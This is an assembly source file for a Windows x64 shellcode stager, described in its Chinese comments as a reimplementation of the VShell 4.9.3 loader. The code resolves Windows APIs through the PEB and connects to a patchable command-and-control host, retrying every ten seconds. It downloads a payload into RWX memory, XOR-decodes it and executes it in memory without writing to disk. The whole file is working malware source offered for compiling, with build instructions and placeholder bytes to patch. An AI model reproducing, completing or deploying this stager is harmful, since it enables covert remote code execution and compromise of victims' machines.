; VShell 4.9.3 自研 Windows x64 PIC stager（纯内存执行版，对齐原版机制）
; 编译：nasm -f bin -DPLAT=w64 [-DWS] -o out.bin sc64.asm
; 占位：host_ph 32B（01x4,09x4,03x4,04x4,05x4,06x4,07x4,08x4 依次）、port_ph d9 03（内存字节序即 BE 端口）
; 机制：
;   1. PEB 定位 kernel32，解析 LoadLibraryA / GetProcAddress / VirtualAlloc / Sleep；
;   2. 加载 ws2_32 并解析 WSAStartup/socket/connect/send/recv/closesocket/gethostbyname；
;   3. 连接失败每 10s（Sleep(10000)）重试；TCP 发 token6 + BE port2 + host32（8 次 4B send）；
;      WS 发 GET /?a=<code>&h=<host>&t=ws_&p=<port> HTTP 请求；
;   4. VirtualAlloc 30MB RWX，循环 recv（块长 0x64000）直到 EOF/关闭，解 XOR 0x99 后 call 首地址内存执行。

BITS 64
default rel

%ifndef PLAT
%define PLAT w64
%endif
%ifidn PLAT, w64
%define TOK 'w64   '
%define CODE 'w64'
%else
%define TOK 'w32   '
%define CODE 'w32'
%endif

; 栈局部偏移（rbp 负偏移；保存寄存器占 rbp-8..rbp-40）
%define A_LL      -0x60
%define A_GPA     -0x68
%define A_VA      -0x70
%define A_SLEEP   -0x78
%define A_WSA     -0x80
%define A_SOCK    -0x88
%define A_CONN    -0x90
%define A_SEND    -0x98
%define A_RECV    -0xA0
%define A_CLOSE   -0xA8
%define A_GHBN    -0xB0

%define L_SOCK    -0xB8
%define L_IP      -0xC0
%define L_BUF     -0xC8
%define L_TOTAL   -0xD0
%define L_BODYPTR -0xD8
%define L_BODYLEN -0xE0
%define L_WSA     -0x300     ; WSADATA 512B（-0x300..-0x100）
%define L_SIN     -0x340     ; sockaddr_in 16B（-0x340..-0x330）
%define L_REQ     -0x1000    ; HTTP 请求缓冲 2KB（-0x1000..-0x800）
%define STACK_ALLOC 0x1108   ; 40 + 0x1108 = 4400，4400 % 16 = 0 → rsp 保持 16B 对齐

%macro RESK 2
    lea rsi, [rel %2]
    call resolve_export
    mov [rbp + %1], rax
%endmacro

%macro RESW 2
    mov rcx, rbx
    lea rdx, [rel %2]
    call qword [rbp + A_GPA]
    mov [rbp + %1], rax
%endmacro

_start:
    push rbp
    mov rbp, rsp
    push rbx
    push r12
    push r13
    push r14
    push r15
    sub rsp, STACK_ALLOC

    ; ---- 找 kernel32（PEB InMemoryOrderModuleList） ----
    mov rax, [gs:0x60]
    mov rax, [rax+0x18]
    lea r12, [rax+0x20]
    mov r13, [r12]
.kw:
    cmp r13, r12
    je finish
    mov r14, [r13+0x20]
    test r14, r14
    jz .kn
    cmp word [r13+0x48], 24
    jne .kn
    mov r15, [r13+0x50]
    lea rsi, [rel k32name]
    xor ecx, ecx
.kc:
    movzx eax, word [r15 + rcx*2]
    or eax, 0x20
    movzx edx, byte [rsi + rcx]
    cmp eax, edx
    jne .kn
    inc ecx
    cmp ecx, 12
    jb .kc
    mov rbx, r14
    jmp .kfound
.kn:
    mov r13, [r13]
    jmp .kw

.kfound:
    RESK A_LL,    s_LoadLibraryA
    RESK A_GPA,   s_GetProcAddress
    RESK A_VA,    s_VirtualAlloc
    RESK A_SLEEP, s_Sleep

    lea rcx, [rel ws2name]
    call qword [rbp + A_LL]
    test rax, rax
    jz finish
    mov rbx, rax                ; rbx = ws2_32 base

    RESW A_WSA,   s_WSAStartup
    RESW A_SOCK,  s_socket
    RESW A_CONN,  s_connect
    RESW A_SEND,  s_send
    RESW A_RECV,  s_recv
    RESW A_CLOSE, s_closesocket
    RESW A_GHBN,  s_gethostbyname

    ; WSAStartup(2.2)
    mov ecx, 0x0202
    lea rdx, [rbp + L_WSA]
    call qword [rbp + A_WSA]
    test eax, eax
    jnz finish

    ; gethostbyname(host_ph) → IPv4 4 字节
    lea rcx, [rel host_ph]
    call qword [rbp + A_GHBN]
    test rax, rax
    jz finish
    mov rax, [rax+24]
    test rax, rax
    jz finish
    mov rax, [rax]
    test rax, rax
    jz finish
    mov eax, [rax]
    mov [rbp + L_IP], rax

.conn_retry:
    mov ecx, 2
    mov edx, 1
    mov r8d, 6
    call qword [rbp + A_SOCK]
    cmp rax, -1
    je .retry_sleep
    mov [rbp + L_SOCK], rax

    lea rdi, [rbp + L_SIN]
    xor eax, eax
    mov qword [rdi], rax
    mov qword [rdi+8], rax
    mov word [rdi], 2
    mov ax, [rel port_ph]       ; 内存两字节即 BE 端口，直接拷入 sin_port
    mov [rdi+2], ax
    mov eax, dword [rbp + L_IP]
    mov [rdi+4], eax

    mov rcx, [rbp + L_SOCK]
    lea rdx, [rbp + L_SIN]
    mov r8d, 16
    call qword [rbp + A_CONN]
    test eax, eax
    jz .connected

    mov rcx, [rbp + L_SOCK]
    call qword [rbp + A_CLOSE]
.retry_sleep:
    mov ecx, 10000              ; 10s 重试间隔（对齐原版）
    call qword [rbp + A_SLEEP]
    jmp .conn_retry

.connected:
%ifdef WS
    ; ---- WS：构造并发送 HTTP GET ----
    lea r13, [rbp + L_REQ]
    mov rdi, r13
    lea rsi, [rel s_get]
    call str_append
    lea rsi, [rel code_str]
    call str_append
    lea rsi, [rel s_andh]
    call str_append
    lea rsi, [rel host_ph]
    call str_append
    lea rsi, [rel s_twsp]
    call str_append
    movzx eax, word [rel port_ph]
    rol ax, 8
    movzx eax, ax
    call append_num_rdi
    lea rsi, [rel s_http]
    call str_append
    lea rsi, [rel host_ph]
    call str_append
    mov byte [rdi], ':'
    inc rdi
    movzx eax, word [rel port_ph]
    rol ax, 8
    movzx eax, ax
    call append_num_rdi
    lea rsi, [rel s_ua]
    call str_append

    mov rdx, rdi
    sub rdx, r13
    mov rcx, [rbp + L_SOCK]
    mov r8, rdx
    mov rdx, r13
    xor r9d, r9d
    call qword [rbp + A_SEND]
    test eax, eax
    jle fail_close
%else
    ; ---- TCP：token 6B + port 2B + host 8×4B ----
    mov rcx, [rbp + L_SOCK]
    lea rdx, [rel token6]
    mov r8d, 6
    xor r9d, r9d
    call qword [rbp + A_SEND]
    cmp eax, 6
    jl fail_close

    mov rcx, [rbp + L_SOCK]
    lea rdx, [rel port_ph]
    mov r8d, 2
    xor r9d, r9d
    call qword [rbp + A_SEND]
    cmp eax, 2
    jl fail_close

    lea r14, [rel host_ph]
    mov r12d, 8
.send_h:
    mov rcx, [rbp + L_SOCK]
    mov rdx, r14
    mov r8d, 4
    xor r9d, r9d
    call qword [rbp + A_SEND]
    test eax, eax
    jle fail_close
    add r14, 4
    dec r12d
    jnz .send_h
%endif

    ; ---- VirtualAlloc 30MB RWX ----
    xor ecx, ecx
    mov edx, 0x1c9c380
    mov r8d, 0x3000
    mov r9d, 0x40
    call qword [rbp + A_VA]
    test rax, rax
    jz fail_close
    mov [rbp + L_BUF], rax
    mov qword [rbp + L_TOTAL], 0

.recv_loop:
    mov rcx, [rbp + L_SOCK]
    mov rdx, [rbp + L_BUF]
    add rdx, [rbp + L_TOTAL]
    mov r8d, 0x64000
    xor r9d, r9d
    call qword [rbp + A_RECV]
    test eax, eax
    jle .recv_done
    movsxd rax, eax
    add [rbp + L_TOTAL], rax
    mov rax, [rbp + L_TOTAL]
    cmp rax, 0x1c00000
    jb .recv_loop

.recv_done:
    mov rcx, [rbp + L_SOCK]
    call qword [rbp + A_CLOSE]

    mov rax, [rbp + L_TOTAL]
    test rax, rax
    jz finish

%ifdef WS
    ; 找 \r\n\r\n 定位 body 起点
    mov r12, [rbp + L_BUF]      ; r12 = buf
    mov r13, [rbp + L_TOTAL]    ; r13 = total
    cmp r13, 4
    jb finish
    xor rcx, rcx
    mov rdx, r13
    sub rdx, 4
.hscan:
    cmp rcx, rdx
    ja finish
    cmp byte [r12 + rcx], 0x0d
    jne .hnext
    cmp byte [r12 + rcx + 1], 0x0a
    jne .hnext
    cmp byte [r12 + rcx + 2], 0x0d
    jne .hnext
    cmp byte [r12 + rcx + 3], 0x0a
    jne .hnext
    add rcx, 4
    mov r14, rcx                ; r14 = 头部长度（body 起始偏移）
    jmp .hfound
.hnext:
    inc rcx
    jmp .hscan
.hfound:
    mov rdi, r12
    mov rsi, r14                ; 只在头部范围内找 Content-Length
    lea rdx, [rel s_cl]
    call find_ci
    mov r8, r13
    sub r8, r14                 ; r8 = 可用 body 字节数
    test rax, rax
    jz .body_ready
    lea rsi, [rax + 15]
.sk:
    mov al, [rsi]
    cmp al, ' '
    je .skn
    cmp al, 9
    je .skn
    jmp .dig
.skn:
    inc rsi
    jmp .sk
.dig:
    xor edx, edx
.digl:
    movzx eax, byte [rsi]
    sub eax, '0'
    cmp eax, 9
    ja .digdone
    imul rdx, rdx, 10
    add rdx, rax
    inc rsi
    jmp .digl
.digdone:
    cmp rdx, r8                 ; min(Content-Length, 可用字节)
    cmova rdx, r8
    mov r8, rdx
.body_ready:
    ; 将 body 从 buf+头长 前移复制到页对齐的 VirtualAlloc 起点 L_BUF，保证 RDI 双模式 exe 入口基址对齐
    mov r9, r8                  ; r9 = body 长度
    mov rsi, r12
    add rsi, r14                ; src = buf + 头长
    mov rdi, [rbp + L_BUF]      ; dst = 页对齐基址
    mov rcx, r9
    cld
    rep movsb
    mov rdi, [rbp + L_BUF]
    mov [rbp + L_BODYPTR], rdi
    mov [rbp + L_BODYLEN], r9
%else
    mov rdi, [rbp + L_BUF]
    mov [rbp + L_BODYPTR], rdi
    mov rax, [rbp + L_TOTAL]
    mov [rbp + L_BODYLEN], rax
%endif

    ; ---- XOR 0x99 ----
    mov rsi, [rbp + L_BODYLEN]
    test rsi, rsi
    jz finish
    xor rcx, rcx
.xor_loop:
    xor byte [rdi + rcx], 0x99
    inc rcx
    cmp rcx, rsi
    jb .xor_loop

    ; ---- 直接 call 缓冲区首地址内存执行（不落盘） ----
    call rdi
    jmp finish

fail_close:
    mov rcx, [rbp + L_SOCK]
    call qword [rbp + A_CLOSE]
finish:
    lea rsp, [rbp - 40]
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp
    ret

; 不可达填充区（位于 finish 的 ret 之后，不会被执行，供构建脚本消除占位字节碰撞）
%ifndef EXTRA_PAD
%define EXTRA_PAD 0
%endif
times EXTRA_PAD db 0

; ---- 辅助：解析导出函数（rbx=模块基址, rsi=函数名 → rax） ----
resolve_export:
    push r12
    push r13
    mov eax, [rbx + 0x3c]
    mov r8d, [rbx + rax + 0x88]
    test r8d, r8d
    jz .fail
    add r8, rbx
    mov r9d, [r8 + 0x18]
    mov r10d, [r8 + 0x20]
    add r10, rbx
    mov r11d, [r8 + 0x24]
    add r11, rbx
    mov r12d, [r8 + 0x1c]
    add r12, rbx
    xor ecx, ecx
.name_loop:
    cmp ecx, r9d
    jae .fail
    mov eax, [r10 + rcx*4]
    lea rdi, [rbx + rax]
    xor edx, edx
.cmp:
    mov al, [rdi + rdx]
    mov r13b, [rsi + rdx]
    cmp al, r13b
    jne .next
    test al, al
    jz .found
    inc edx
    jmp .cmp
.next:
    inc ecx
    jmp .name_loop
.found:
    movzx eax, word [r11 + rcx*2]
    mov eax, [r12 + rax*4]
    add rax, rbx
    pop r13
    pop r12
    ret
.fail:
    xor eax, eax
    pop r13
    pop r12
    ret

str_append:
    mov al, [rsi]
    test al, al
    jz .done
    mov [rdi], al
    inc rsi
    inc rdi
    jmp str_append
.done:
    ret

append_num_rdi:
    sub rsp, 32
    xor r8d, r8d
    mov ecx, 10
.loop:
    xor edx, edx
    div ecx
    add dl, '0'
    mov [rsp + r8], dl
    inc r8d
    test eax, eax
    jnz .loop
.out:
    dec r8d
    mov al, [rsp + r8]
    mov [rdi], al
    inc rdi
    test r8d, r8d
    jnz .out
    add rsp, 32
    ret

find_ci:                        ; rdi=hay, rsi=len, rdx=needle → rax
    mov r10, rdx
    xor r8d, r8d
.nl:
    cmp byte [r10 + r8], 0
    je .nl_done
    inc r8
    jmp .nl
.nl_done:
    xor r11d, r11d
.fo:
    mov rax, rsi
    sub rax, r8
    jb .none
    cmp r11, rax
    ja .none
    xor r9d, r9d
.fi:
    cmp r9, r8
    jae .hit
    lea rcx, [rdi + r11]
    mov al, [rcx + r9]
    or al, 0x20
    movzx ecx, byte [rdx + r9]
    or cl, 0x20
    cmp al, cl
    jne .next
    inc r9
    jmp .fi
.next:
    inc r11
    jmp .fo
.hit:
    lea rax, [rdi + r11]
    ret
.none:
    xor eax, eax
    ret

align 8, db 0
token6:     db TOK
host_ph:    db 1,1,1,1, 9,9,9,9, 3,3,3,3, 4,4,4,4, 5,5,5,5, 6,6,6,6, 7,7,7,7, 8,8,8,8
port_ph:    dw 0x03d9
code_str:   db CODE, 0
k32name:    db "kernel32.dll", 0
ws2name:    db "ws2_32.dll", 0
s_LoadLibraryA: db "LoadLibraryA", 0
s_GetProcAddress: db "GetProcAddress", 0
s_VirtualAlloc: db "VirtualAlloc", 0
s_Sleep:    db "Sleep", 0
s_WSAStartup: db "WSAStartup", 0
s_socket:   db "socket", 0
s_connect:  db "connect", 0
s_send:     db "send", 0
s_recv:     db "recv", 0
s_closesocket: db "closesocket", 0
s_gethostbyname: db "gethostbyname", 0
s_get:  db "GET /?a=", 0
s_andh: db "&h=", 0
s_twsp: db "&t=ws_&p=", 0
s_http: db " HTTP/1.1", 13, 10, "Host: ", 0
s_ua:   db 13, 10, "User-Agent: Mozilla/5.0", 13, 10, "Connection: close", 13, 10, 13, 10, 0
s_cl:   db "content-length:", 0
